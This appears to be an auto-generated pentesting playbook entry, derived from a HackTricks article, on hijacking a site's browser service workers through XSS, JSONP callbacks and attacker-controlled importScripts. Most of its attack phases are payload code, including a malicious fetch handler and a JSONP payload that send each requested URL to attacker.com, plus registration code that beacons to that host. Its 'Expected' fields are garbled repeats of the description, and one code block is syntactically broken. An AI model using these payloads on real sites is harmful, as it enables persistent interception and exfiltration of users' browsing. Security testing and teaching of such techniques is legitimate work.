# Abusing Service Workers

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25241335FA1E0BAB`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/xss-cross-site-scripting/abusing-service-workers.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xss-cross-site-scripting/abusing-service-workers.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

A service worker is a script run by your browser in the background, separate from any web page, enabling features that don't require a web page or user interaction, thus enhancing offline and background processing capabilities. Detailed information on service workers can be found here. By exploiting service workers within a vulnerable web domain, attackers can gain control over the victim's interactions with all pages within that domain.

## Concept

A service worker is a script run by your browser in the background, separate from any web page, enabling features that don't require a web page or user interaction, thus enhancing offline and background processing capabilities. Detailed information on service workers can be found here. By exploiting service workers within a vulnerable web domain, attackers can gain control over the victim's interactions with all pages within that domain.

## Objective

Reproduce the documented solution for Abusing Service Workers and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Attack Creating a Service Worker
- Attack Creating a Service Worker (command 2)
- Attack Creating a Service Worker (command 3)
- Abusing `importScripts` in a SW via DOM Clobbering

## Tools

file

## Phases

### exploitation: Attack Creating a Service Worker

In order to exploit this vulnerability you need to find: A way to upload arbitrary JS files to the server and a XSS to load the service worker of the uploaded JS file A vulnerable JSONP request where you can manipulate the output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker. In the following example I'm going to present a code to register a new service worker that will listen to the fetch event and will send to the attackers server

```javascript
self.addEventListener('fetch', function(e) {
  e.respondWith(caches.match(e.request).then(function(response) {
    fetch('https://attacker.com/fetch_url/' + e.request.url)
});
```

**Expected:** output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker.

### exploitation: Attack Creating a Service Worker (command 2)

In order to exploit this vulnerability you need to find: A way to upload arbitrary JS files to the server and a XSS to load the service worker of the uploaded JS file A vulnerable JSONP request where you can manipulate the output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker. In the following example I'm going to present a code to register a new service worker that will listen to the fetch event and will send to the attackers server

```javascript
window.addEventListener('load', function() {
var sw = "/uploaded/ws_js.js";
navigator.serviceWorker.register(sw, {scope: '/'})
  .then(function(registration) {
    var xhttp2 = new XMLHttpRequest();
    xhttp2.open("GET", "https://attacker.com/SW/success", true);
    xhttp2.send();
  }, function (err) {
    var xhttp2 = new XMLHttpRequest();
    xhttp2.open("GET", "https://attacker.com/SW/error", true);
    xhttp2.send();
  });
});
```

**Expected:** output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker.

### exploitation: Attack Creating a Service Worker (command 3)

In order to exploit this vulnerability you need to find: A way to upload arbitrary JS files to the server and a XSS to load the service worker of the uploaded JS file A vulnerable JSONP request where you can manipulate the output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker. In the following example I'm going to present a code to register a new service worker that will listen to the fetch event and will send to the attackers server

```javascript
var sw = "/jsonp?callback=onfetch=function(e){ e.respondWith(caches.match(e.request).then(function(response){ fetch('https://attacker.com/fetch_url/' + e.request.url) }) )}//";
```

**Expected:** output (with arbitrary JS code) and a XSS to load the JSONP with a payload that will load a malicious service worker.

### analysis: Abusing `importScripts` in a SW via DOM Clobbering

The function importScripts called from a Service Worker can import a script from a different domain. If this function is called using a parameter that an attacker could modify he would be able to import a JS script from his domain and get XSS. This even bypasses CSP protections. Example vulnerable code: index.html sw.js

Documented artifact:

navigator.serviceWorker.register('/dom-invader/testcases/augmented-dom-import-scripts/sw.js' + location.search);
  // attacker controls location.search

### analysis: Abusing `importScripts` in a SW via DOM Clobbering (command 2)

The function importScripts called from a Service Worker can import a script from a different domain. If this function is called using a parameter that an attacker could modify he would be able to import a JS script from his domain and get XSS. This even bypasses CSP protections. Example vulnerable code: index.html sw.js

```javascript
const searchParams = new URLSearchParams(location.search);
let host = searchParams.get('host');
self.importScripts(host + "/sw_extra.js");
//host can be controllable by an attacker
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/xss-cross-site-scripting/abusing-service-workers.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xss-cross-site-scripting/abusing-service-workers.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
